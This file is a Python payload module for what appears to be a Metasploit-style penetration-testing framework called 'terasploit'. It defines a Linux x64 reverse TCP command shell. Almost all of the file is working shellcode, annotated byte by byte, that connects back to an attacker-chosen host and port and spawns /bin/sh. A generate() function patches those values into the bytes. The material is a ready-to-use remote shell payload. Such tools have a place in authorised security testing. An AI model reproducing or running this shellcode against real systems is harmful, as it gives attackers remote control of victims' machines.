import ipaddress
import struct
from collections.abc import Mapping, Sequence

from libs.arch import ARCH_X64
from libs.platform import PLATFORM_LINUX
from terasploit.module.payload import (
    SINGLE,
    Payload,
    PayloadHandler,
)


class TerasploitModule(Payload):
    """Linux x64 Command Shell, Reverse TCP Inline."""

    NAME: str = "Linux x64 Command Shell, Reverse TCP Inline."
    DESCRIPTION: str = "Connect back to attacker and spawn a command shell (Linux x64)"
    AUTHOR: Sequence = ["ricky", "4steroth"]
    LICENSE: str = "BSD-3-CLAUSE"
    VERSION: str = "1.1"
    RANK: str = "normal"
    REFERENCES: Sequence = [
        "modules/payloads/singles/linux/x64/shell_reverse_tcp.rb",
    ]
    PAYLOAD_TYPE: str = SINGLE
    HANDLER: object = PayloadHandler.ReverseTCP
    CACHED_SIZE: int = 74
    ARCH: Sequence = [ARCH_X64]
    PLATFORM: Sequence = [PLATFORM_LINUX]
    PAYLOAD: Mapping = {
        "Offsets": {"LHOST": [20, ipaddress.IPv4Address], "LPORT": [18, ">H"]},
        "Payload": bytearray(
            b"\x6a\x29"  # pushq  $0x29
            + b"\x58"  # pop    %rax
            + b"\x99"  # cltd
            + b"\x6a\x02"  # pushq  $0x2
            + b"\x5f"  # pop    %rdi
            + b"\x6a\x01"  # pushq  $0x1
            + b"\x5e"  # pop    %rsi
            + b"\x0f\x05"  # syscall
            + b"\x48\x97"  # xchg   %rax,%rdi
            + b"\x48\xb9\x02\x00"  # movabs $0x100007fb3150002,%rcx
            + b"\x15\xb3"
            + b"\x7f\x00\x00\x01"
            + b"\x51"  # push   %rcx
            + b"\x48\x89\xe6"  # mov    %rsp,%rsi
            + b"\x6a\x10"  # pushq  $0x10
            + b"\x5a"  # pop    %rdx
            + b"\x6a\x2a"  # pushq  $0x2a
            + b"\x58"  # pop    %rax
            + b"\x0f\x05"  # syscall
            + b"\x6a\x03"  # pushq  $0x3
            + b"\x5e"  # pop    %rsi
            + b"\x48\xff\xce"  # dec    %rsi
            + b"\x6a\x21"  # pushq  $0x21
            + b"\x58"  # pop    %rax
            + b"\x0f\x05"  # syscall
            + b"\x75\xf6"  # jne    27 <dup2_loop>
            + b"\x6a\x3b"  # pushq  $0x3b
            + b"\x58"  # pop    %rax
            + b"\x99"  # cltd
            + b"\x48\xbb\x2f\x62\x69\x6e\x2f"  # movabs $0x68732f6e69622f,%rbx
            + b"\x73\x68\x00"
            + b"\x53"  # push   %rbx
            + b"\x48\x89\xe7"  # mov    %rsp,%rdi
            + b"\x52"  # push   %rdx
            + b"\x57"  # push   %rdi
            + b"\x48\x89\xe6"  # mov    %rsp,%rsi
            + b"\x0f\x05",  # syscall
        ),
    }
    OPTIONS: Sequence[str] = ["LHOST", "LPORT"]

    def generate(self, ctx) -> bytes:
        """Generate the payload."""
        payload = bytearray(self.PAYLOAD["Payload"])
        offsets = self.PAYLOAD["Offsets"]

        lhost_offset, lhost_converter = offsets["LHOST"]
        lport_offset, lport_format = offsets["LPORT"]

        packed_host = lhost_converter(ctx.get_option("LHOST")).packed
        packed_port = struct.pack(
            lport_format,
            int(ctx.get_option("LPORT")),
        )

        payload[lhost_offset : lhost_offset + len(packed_host)] = packed_host
        payload[lport_offset : lport_offset + len(packed_port)] = packed_port

        return bytes(payload)
